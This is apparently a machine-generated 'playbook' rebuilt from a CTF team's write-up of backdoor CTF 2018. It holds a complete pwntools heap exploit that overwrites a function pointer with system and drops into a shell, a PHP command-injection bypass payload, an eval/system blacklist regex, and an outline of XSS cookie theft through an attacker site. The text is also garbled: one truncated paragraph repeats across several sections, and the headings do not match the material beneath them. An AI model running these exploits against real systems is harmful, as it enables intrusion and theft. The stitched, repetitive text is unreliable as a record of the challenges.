# backdoor CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B45404E6E100DE9D`
> Repository: balsn/ctf_writeup
> Original path: 20180317-backdoorctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180317-backdoorctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** 20180317 Backdoorctf
**Difficulty:** 

## Description

In this challenge, you will get a binary file. After some investigation, you find out that it's a Haskell binary. This binary will take your input string and do some encoding, then it will compare your encoded string with the encoded flag. Here is an example You can find out that CTF will become dE4. If encode both string in hex, you will find out the secret. Hex("CTF") = "435446"; Hex("dE4") = "644534"; git cat-file -p ... if (preg_match('/(base64_|eval|system|shell_|exec|php_)/i', $input)){//no coomand injection bad_hacking_penalty(); return false; } ... } if (is_clean($user_ans)) { assert("'$real_ans' === '$user_ans'") ... } 'OR ("sys"."tem")("cat rand*") OR' document.getElementById('call

## Concept

In this challenge, you will get a binary file. After some investigation, you find out that it's a Haskell binary. This binary will take your input string and do some encoding, then it will compare your encoded string with the encoded flag. Here is an example You can find out that CTF will become dE4. If encode both string in hex, you will find out the secret. Hex("CTF") = "435446"; Hex("dE4") = "644534"; git cat-file -p ... if (preg_match('/(base64_|eval|system|shell_|exec|php_)/i', $input)){//no coomand injection bad_hacking_penalty(); return false; } ... } if (is_clean($user_ans)) { assert("'$real_ans' === '$user_ans'") ... } 'OR ("sys"."tem")("cat rand*") OR' document.getElementById('call

## Objective

Reproduce the documented solution for backdoor CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- shelter (sces60107)
- re-curse (sces60107)
- re-curse (sces60107) (command 2)
- re-curse (sces60107) (command 3)

## Tools

netcat, python, pwntools, gdb, file, zsteg, git, dig

## Phases

### analysis: shelter (sces60107)

Perform the documented shelter (sces60107) step.

```python
from pwn import *

r=remote("{target_ip}",8088)
#r=process("./challenge")
#context.terminal = ['gnome-terminal', '-x', 'sh', '-c']
#gdb.attach(proc.pidof(r)[0],'b *0x0804A65D\nc\n')

# We want to overwrite the function on the heap
# We can overwrite prev-size so that we can forge a chunk that will overlap with other chunk

r.recvuntil("choice > ")
r.sendline("3")
r.recvuntil("at ")
help=int(r.recvline(),16)
print hex(help)

system=help-0xc1a+0xa30
r.recvuntil("choice > ")
r.sendline("1")
r.recvuntil("content >")
r.send("a"*0xc8+p64(0x90)+p64(0x111))
r.recvuntil("at ")
heap0=int(r.recvline()[:-2],16)
print hex(heap0)

r.recvuntil("choice > ")
r.sendline("1")
r.recvuntil("content >")
r.send("a"*0xc8+p64(0x90)+p64(0x121)+p64(heap0+0x300)+p64(heap0+0x300))
r.recvuntil("at ")
heap1=int(r.recvline()[:-2],16)
print hex(heap1)

r.recvuntil("choice > ")
r.sendline("1")
r.recvuntil("content >")
r.send(p64(heap1+0xd0)*10)
r.recvuntil("at ")
heap2=int(r.recvline()[:-2],16)
print hex(heap2)

r.recvuntil("choice > ")
r.sendline("1")
r.recvuntil("content >")
r.send(p64(heap1+0xd0)*10)
r.recvuntil("at ")
heap3=int(r.recvline()[:-2],16)
print hex(heap3)

r.recvuntil("choice > ")
r.sendline("2")
r.recvuntil("note >")
r.sendline("2")

r.recvuntil("choice > ")
r.sendline("1")
r.recvuntil("content >")
r.send("a"*0xe8+p64(0x120)+"\x00")
r.recvuntil("at ")
heap2=int(r.recvline()[:-2],16)
print hex(heap2)

r.recvuntil("choice > ")
r.sendline("2")
r.recvuntil("note >")
r.sendline("3")

r.recvuntil("choice > ")
r.sendline("1")
r.recvuntil("content >")
r.send(p64(system)*10)
r.recvuntil("at ")
heap2=int(r.recvline()[:-2],16)
print hex(heap2)

r.recvuntil("choice > ")
r.sendline("2")
r.recvuntil("note >")
r.sendline("2")
r.interactive()
```

### analysis: re-curse (sces60107)

In this challenge, you will get a binary file. After some investigation, you find out that it's a Haskell binary. This binary will take your input string and do some encoding, then it will compare your encoded string with the encoded flag. Here is an example You can find out that CTF will become dE4. If encode both string in hex, you will find out the secret. Hex("CTF") = "435446"; Hex("dE4") = "644534"; git cat-file -p ... if (preg_match('/(base64_|eval|system|shell_|exec|php_)/i', $input)){//n

Documented artifact:
This binary reverse the hex string.

After knowing that encode algorithm, we just need find out the encoded flag.

Finally, the flag is `<REDACTED_FLAG>`

### mind-fcuk (sces60107)

You will get a binary from this challenge.

First we can just execute it, and see what will happen.

It has four keys.

This binary will divide your input into four parts, and each part will be compared with those keys repectively after doing some encoding.

The first part is ROT13.
The second one is XOR.
For the third one and four one, I just mantain a mapping table instead of reversing the algorithm.

At the end I can produce the flag.

The flag is `<REDACTED_FLAG>`

## forensic

### random-noise (qazwsxedcrfvtg14 sces60107)

There are two phase in this challenge.

At the begining, you can use `zsteg` to find out the first clue `key for vigenere cipher: THISKEYCANTBEGUESSED (not the flag)
`

And you also get another png file.
After some investigation, you find out that some color ex

**Expected:** There is a obvious command injection, and it can be bypassed easily.

The payload:
...
It utilizes `postMessage` API to render the HTML content.
...
Also, sending a URL in `get hired` page allows the admin to browse a foreign site. Therefore, we just create a `evilsite.com` with the content below. The admin will post the XSS payload to iFrame, and we are able to get the cookie.
...
### Get-hired 2 (unsolved, written by bookgin)

It adds an origin verification function.

### analysis: re-curse (sces60107) (command 2)

In this challenge, you will get a binary file. After some investigation, you find out that it's a Haskell binary. This binary will take your input string and do some encoding, then it will compare your encoded string with the encoded flag. Here is an example You can find out that CTF will become dE4. If encode both string in hex, you will find out the secret. Hex("CTF") = "435446"; Hex("dE4") = "644534"; git cat-file -p ... if (preg_match('/(base64_|eval|system|shell_|exec|php_)/i', $input)){//n

Documented artifact:
Soon you can find out the flag pictures.

## crypto

## web

### BF-CAPTCHA-REVENGE (solved by qazwsxedcrfvtg14, written by bookgin)

The challenge is a website which shows some brainfuck code and an audio captcha, and I don't bother to solve it at all.

First, the descrition of the challenge gives us the hint about the `.git`. We use [GitTools](https://github.com/internetwache/GitTools) to crwal the repository.

>rnehra01 loves to version control and has made these captchas as good as hell.

In the source code:

**Expected:** There is a obvious command injection, and it can be bypassed easily.

The payload:
...
It utilizes `postMessage` API to render the HTML content.
...
Also, sending a URL in `get hired` page allows the admin to browse a foreign site. Therefore, we just create a `evilsite.com` with the content below. The admin will post the XSS payload to iFrame, and we are able to get the cookie.
...
### Get-hired 2 (unsolved, written by bookgin)

It adds an origin verification function.

### analysis: re-curse (sces60107) (command 3)

In this challenge, you will get a binary file. After some investigation, you find out that it's a Haskell binary. This binary will take your input string and do some encoding, then it will compare your encoded string with the encoded flag. Here is an example You can find out that CTF will become dE4. If encode both string in hex, you will find out the secret. Hex("CTF") = "435446"; Hex("dE4") = "644534"; git cat-file -p ... if (preg_match('/(base64_|eval|system|shell_|exec|php_)/i', $input)){//n

Documented artifact:
Acctually I'm trying to create a reverse shell, but `system` seems to be more efficient and effective to retrieve the flag.

Of course, I guess some team will solve all the reCAPTCHA to get the flag, and [P4](https://github.com/p4-team/ctf/tree/master/2018-03-18-backdoor-ctf/web_captcha) proves that.

### Get-hired (solved by sasdf, written by bookgin)

In `call.js`, this is vulenrable to XSS:

**Expected:** There is a obvious command injection, and it can be bypassed easily.

The payload:
...
It utilizes `postMessage` API to render the HTML content.
...
Also, sending a URL in `get hired` page allows the admin to browse a foreign site. Therefore, we just create a `evilsite.com` with the content below. The admin will post the XSS payload to iFrame, and we are able to get the cookie.
...
### Get-hired 2 (unsolved, written by bookgin)

It adds an origin verification function.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180317-backdoorctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180317-backdoorctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
